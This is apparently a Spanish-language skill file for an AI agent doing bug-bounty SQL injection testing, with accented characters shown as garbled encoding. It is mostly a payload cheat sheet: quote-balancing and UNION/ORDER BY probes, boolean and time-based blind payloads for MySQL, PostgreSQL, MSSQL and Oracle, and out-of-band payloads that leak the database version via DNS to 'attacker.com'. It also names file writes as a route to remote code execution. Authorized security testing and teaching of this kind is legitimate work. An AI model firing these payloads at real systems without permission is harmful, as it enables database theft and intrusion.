---
name: bug-bounty-sqli
cwe: [CWE-89]
description: AuditorÃ­a, identificaciÃ³n y explotaciÃ³n de vulnerabilidades SQL Injection (SQLi) en aplicaciones web, APIs y plugins de CMS. Incluye mÃ©todos de extracciÃ³n in-band, blind, time-based y out-of-band.
---

# Skill: SQL Injection (SQLi) Assessment & Exploitation

Esta habilidad permite al agente identificar puntos de entrada vulnerables a inyecciÃ³n SQL en consultas SQL dinÃ¡micas no parametrizadas, evadir sanitizaciones bÃ¡sicas y elevar el impacto (acceso a bases de datos, exfiltraciÃ³n de tablas, RCE via `SELECT INTO OUTFILE` o funciones de sistema).

## ðŸ“Œ Tipos de InyecciÃ³n y DiagnÃ³stico

### 1. In-Band SQLi (Union-Based / Error-Based)
- Probar balanceo de comillas: `'`, `"`, `')`, `"))`.
- DetecciÃ³n de errores explÃ­citos (`Syntax error in SQL statement`, `Unclosed quotation mark`).
- Mapeo de columnas mediante `ORDER BY 1,2,3...` y `UNION SELECT NULL, NULL, NULL...`.

### 2. Blind SQLi (Boolean-Based)
- Comparar respuestas entre condiciones verdaderas y falsas:
  - `AND 1=1` vs `AND 1=2`
  - `' AND '1'='1` vs `' AND '1'='2`

### 3. Time-Based Blind SQLi
- Introducir retardos de tiempo en la respuesta del servidor:
  - **MySQL**: `AND SLEEP(5)`
  - **PostgreSQL**: `AND pg_sleep(5)`
  - **MSSQL**: `; WAITFOR DELAY '0:0:5'`
  - **Oracle**: `AND dbms_pipe.receive_message('a', 5)`

### 4. Out-of-Band SQLi (OOB / DNS-HTTP Exfiltration)
- Provocar resoluciones DNS a un dominio controlado por el auditor (`DNSlog`, `Interactsh`):
  - **MySQL**: `SELECT LOAD_FILE(CONCAT('\\\\',(SELECT version()),'.attacker.com\\a'))`
  - **MSSQL**: `EXEC master..xp_dirtree '//attacker.com/a'`

---

## ðŸ“š Casos HistÃ³ricos de Referencia

Para consultar write-ups de SQLi en empresas como Yahoo, GitHub Enterprise y Uber:
[sqli-techniques.md](file:///C:/Users/logir/.gemini/antigravity-ide/scratch/bug-bounty-skills/skills/bug-bounty-sqli/references/sqli-techniques.md)
